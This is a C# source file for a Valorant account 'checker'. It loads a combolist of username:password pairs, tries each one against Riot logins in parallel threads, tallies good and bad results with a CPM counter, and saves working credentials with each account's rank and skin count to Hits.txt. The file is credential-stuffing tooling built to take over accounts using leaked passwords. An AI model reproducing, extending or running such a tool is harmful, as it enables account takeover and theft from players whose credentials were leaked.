using System;
using System.Collections.Generic;
using System.Linq;
using System.Threading;
using System.Threading.Tasks;
using ValorantGodChecker.Core;
using ValorantGodChecker.Models;

namespace ValorantGodChecker
{
    class Program
    {
        // Biến toàn cục để thống kê
        static int Total = 0, Checked = 0, Goods = 0, Bads = 0, Errors = 0;
        static long StartTime = 0;
        static object _consoleLock = new object();

        static async Task Main(string[] args)
        {
            Console.Title = "Initializing...";
            DrawBanner();

            // 1. Khởi động Database
            await SkinDatabase.InitializeAsync();

            // 2. Nhập file Combo
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.Write("\n[?] Enter path to combolist (user:pass): ");
            Console.ResetColor();
            string path = Console.ReadLine()?.Trim('"');

            if (!System.IO.File.Exists(path))
            {
                Console.WriteLine("[!] File not found!");
                return;
            }

            var lines = System.IO.File.ReadAllLines(path).Distinct().ToList();
            Total = lines.Count;

            Console.Write($"[?] Threads (5-10): ");
            if (!int.TryParse(Console.ReadLine(), out int maxThreads)) maxThreads = 1;

            // 3. Chạy luồng cập nhật UI (Title Bar)
            StartTime = DateTimeOffset.Now.ToUnixTimeMilliseconds();
            _ = Task.Run(() => MonitorLoop());

            // 4. Bắt đầu Check
            var authService = new RiotAuthService();
            var checkerService = new ValoCheckerService();
            var options = new ParallelOptions { MaxDegreeOfParallelism = maxThreads };

            Console.Clear();
            DrawBanner();
            Console.WriteLine($"[*] Running with {maxThreads} threads...");
            Console.WriteLine("----------------------------------------------------------------");

            // PARALLEL LOOP: "Trái tim" của tool
            await Parallel.ForEachAsync(lines, options, async (line, ct) =>
            {
                var parts = line.Split(':');
                if (parts.Length < 2) { Interlocked.Increment(ref Errors); Interlocked.Increment(ref Checked); return; }

                try
                {
                    var tokens = authService.Login(parts[0], parts[1]);
                    if (tokens != null)
                    {
                        var info = await checkerService.CheckAccountAsync(tokens);
                        LogGood(info, line);
                        Interlocked.Increment(ref Goods);
                    }
                    else
                    {
                        Interlocked.Increment(ref Bads);
                        Console.WriteLine($"[BAD] {parts[0]} - Wrong pass or 2FA");
                    }
                }
                catch (Exception ex)
                {
                    Interlocked.Increment(ref Errors);
                    Console.WriteLine($"[ERROR] {parts[0]} - {ex.Message}");
                }
                finally { Interlocked.Increment(ref Checked); }
            });

            Console.WriteLine("\n[DONE] Checking completed.");
            Console.ReadLine();
        }

        static void MonitorLoop()
        {
            while (Checked < Total)
            {
                long elapsedMs = DateTimeOffset.Now.ToUnixTimeMilliseconds() - StartTime;
                double seconds = elapsedMs / 1000.0;
                int cpm = (int)(Checked / (seconds / 60.0));

                Console.Title = $"Checked: {Checked}/{Total} | Good: {Goods} | Bad: {Bads} | CPM: {cpm}";
                Thread.Sleep(500);
            }
        }

        static void LogGood(AccountInfo info, string originalLine)
        {
            lock (_consoleLock)
            {
                Console.ForegroundColor = ConsoleColor.Green;
                int skinCount = info.SkinsByTier.Sum(x => x.Value.Count);
                Console.WriteLine($"[GOOD] {info.RiotId} | Rank: {info.Rank} | Skins: {skinCount} | VP: {info.VP}");
                Console.ResetColor();

                System.IO.File.AppendAllText("Hits.txt", $"{originalLine} | Skins: {skinCount} | Rank: {info.Rank}\n");
            }
        }

        static void DrawBanner()
        {
            Console.ForegroundColor = ConsoleColor.Cyan;
            Console.WriteLine(">> VALORANT GOD CHECKER - C# OPTIMIZED EDITION <<");
            Console.ResetColor();
        }
    }
}